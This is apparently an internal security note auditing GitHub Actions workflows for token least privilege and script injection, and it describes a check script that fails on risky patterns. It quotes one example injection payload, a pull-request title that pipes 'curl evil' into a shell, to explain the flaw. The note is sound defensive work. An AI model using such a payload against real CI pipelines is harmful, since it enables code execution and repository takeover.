# Security front: GITHUB_TOKEN least privilege and workflow injection

## Why (research, own words)

Every job receives a `GITHUB_TOKEN`. If the workflow does not say how much
power it has, it gets the repository or organisation default, which on older
repos is read+write on contents, packages, pull requests and more. Any step
that goes wrong (a hijacked action, a poisoned dependency, a script bug) then
holds a token that can push code or publish a package. GitHub's hardening
guide says to give the token the minimum, start with `contents: read`, and
raise a scope only on the job that needs it. A top-level `permissions:` block
makes the baseline explicit; a per-job block overrides it for one job.

Two dangerous patterns turn event data into code:

- `${{ github.event.pull_request.title }}` (or a branch name, a commit message,
  `github.head_ref`) pasted into a `run:` step. GitHub expands the expression
  into the script text before the shell reads it, so a title like
  `"; curl evil | sh #` runs. Fix: pass it through `env:` and use `"$VAR"`.
- `pull_request_target` (runs in the base repo with a write token and secrets)
  combined with a checkout of the PR head: untrusted code runs with those
  powers. No vended workflow needs the trigger, so the check refuses it.

Sources:

- GitHub, "Security hardening for GitHub Actions" (sections "Use secrets",
  "Good practices for mitigating script injection attacks", "Controlling
  permissions for GITHUB_TOKEN"):
  https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions
- GitHub, "Controlling permissions for GITHUB_TOKEN":
  https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token
- OpenSSF Scorecard, "Token-Permissions" (top-level should be read-only; write
  only per job; `write-all` is the worst score) and "Dangerous-Workflow"
  (`pull_request_target` with PR-head checkout; untrusted input in scripts):
  https://github.com/ossf/scorecard/blob/main/docs/checks.md#token-permissions
  https://github.com/ossf/scorecard/blob/main/docs/checks.md#dangerous-workflow

Honest limit: a least-privilege token limits damage, it does not make a
malicious step safe, and secrets passed to a step are outside this check.

## Audit of the vended workflows (2026-12-12)

Scope: `prod-new/template/.github/workflows/{ci,pr,nightly}.yaml`, the 14
`prod-new/modules/**/.github/workflows/*.yml`, and the infra-terraform example
`ci/terraform.yml`. template-crud vends no workflow.

- Every file already has a top-level `permissions: contents: read`. No
  `write-all`, no `pull_request_target`.
- Elevations: `pr.yaml` `attest-build` (`id-token`, `attestations`, needs
  attest-build-provenance); terraform plan/apply/drift (`id-token`, needs
  configure-aws-credentials); `monorepo-ci` `required` (`actions: read`, a read
  scope). All justified, all per job.
- `${{ github.event.* }}` appears 6 times, never inside a `run:`: `env:` blocks
  (ci.yaml acceptance base, monorepo-ci, php/ruby BASE_SHA) and one
  `build-args:` input of a build action (`head_commit.timestamp`, a machine
  timestamp, not attacker-chosen text). Nothing to fix; the check keeps it so.

## The check

`prod-new/template/scripts/workflow-permissions-fitness.sh` (selftest:
`scripts/tests/workflow-permissions-fitness-selftest.sh`), run by `make
workflow-permissions-fitness` inside `make check-fast` of every generated
repo. FAILs on: no top-level `permissions:`; `write-all` anywhere; any `write`
scope at the top level; a job `<scope>: write` with no step using an action
from the allowlist for that scope (`id-token` -> attest / aws configure
credentials / gcp auth / azure login; `attestations` -> attest; `packages` ->
docker login / build-push; any other write scope is never allowed);
`pull_request_target`; `${{ github.event.` or `${{ github.head_ref` inside a
`run:` value or block. Also FAILs a scan with no file or no job.

Not covered: flow-style YAML, `actions/github-script` `script:` bodies,
composite/reusable workflow internals, and whether a job's token is actually
used by the step that justifies the scope.

## This repo's own workflows (reported, not changed)

`.github/workflows/*.yaml` of production-skills: running the check against it
is clean (10 jobs, 1 workflow file): top-level read-only permissions, no
elevated scope, no `pull_request_target`, no event data in `run:`.

## This repo (production-skills' own `.github/workflows`, audited 2026-12-13)

Scope: `.github/workflows/pr.yaml`, the only workflow (10 jobs). Same rules as
the vended template.

Clean already: top-level `permissions: contents: read`, no job elevation, no
`write-all`; trigger is `pull_request` + push to master (no
`pull_request_target`, no checkout of PR head with secrets); no
`actions/github-script`; every `uses:` is a 40-hex SHA. Caches: every
`actions/cache` on a PR is `restore` only, `save` steps run only on a push to
master after green, so a PR cannot poison a cache a later master run
trusts. `download-artifact` in `attest` fetches the shards' TSV evidence and
only concatenates it (never executes it); `make evidence` re-checks run id,
command string and tree per line.

Findings and fixes:
1. `${{ strategy.job-total }}` in the shard-count step of `selftests` moved to
   `env:`. `${{ github.base_ref }}` / `github.event_name` / `matrix.shard`
   in the suite-inputs trace step, `matrix.shard` in the selftests step,
   `matrix.leg` (eval) and `matrix.suites|i|n` (mutation-modes) were moved to
   `env:` too (p81); `pr-workflow-graph-selftest.sh` now binds the step env
   itself to execute the step, pins the env map, and fails on ANY `${{` in a
   `run:`.
2. The fitness script was never run on this repo. `make actionlint` (the
   `ci-workflows-valid` gate, run by `make check-fast` in the `fast` job) now
   also runs `prod-new/template/scripts/workflow-permissions-fitness.sh
   --strict-run-exprs .github/workflows`.

Strictness (p81): `workflow-permissions-fitness.sh --strict-run-exprs` makes
ANY `${{ }}` inside a `run:` a finding (no allowlist: a constant needs none);
`make actionlint` runs it that way on this repo. The default mode still lets
a non-event expression through, for vended repos that have not adopted it.

Left, on purpose: `go install
actionlint@v1.7.7` is a tag, not a digest (fallback path only; the cached
binary is keyed by pin); action SHA comments carry only the major (`# v4`).

Proof: script clean on the repo; injecting `${{ github.head_ref }}` into a
`run:` and dropping the top-level `permissions:` each turn it RED (on copies
under a scratch dir). Not proven locally: actionlint (not installed; the CI
`fast` job runs it).
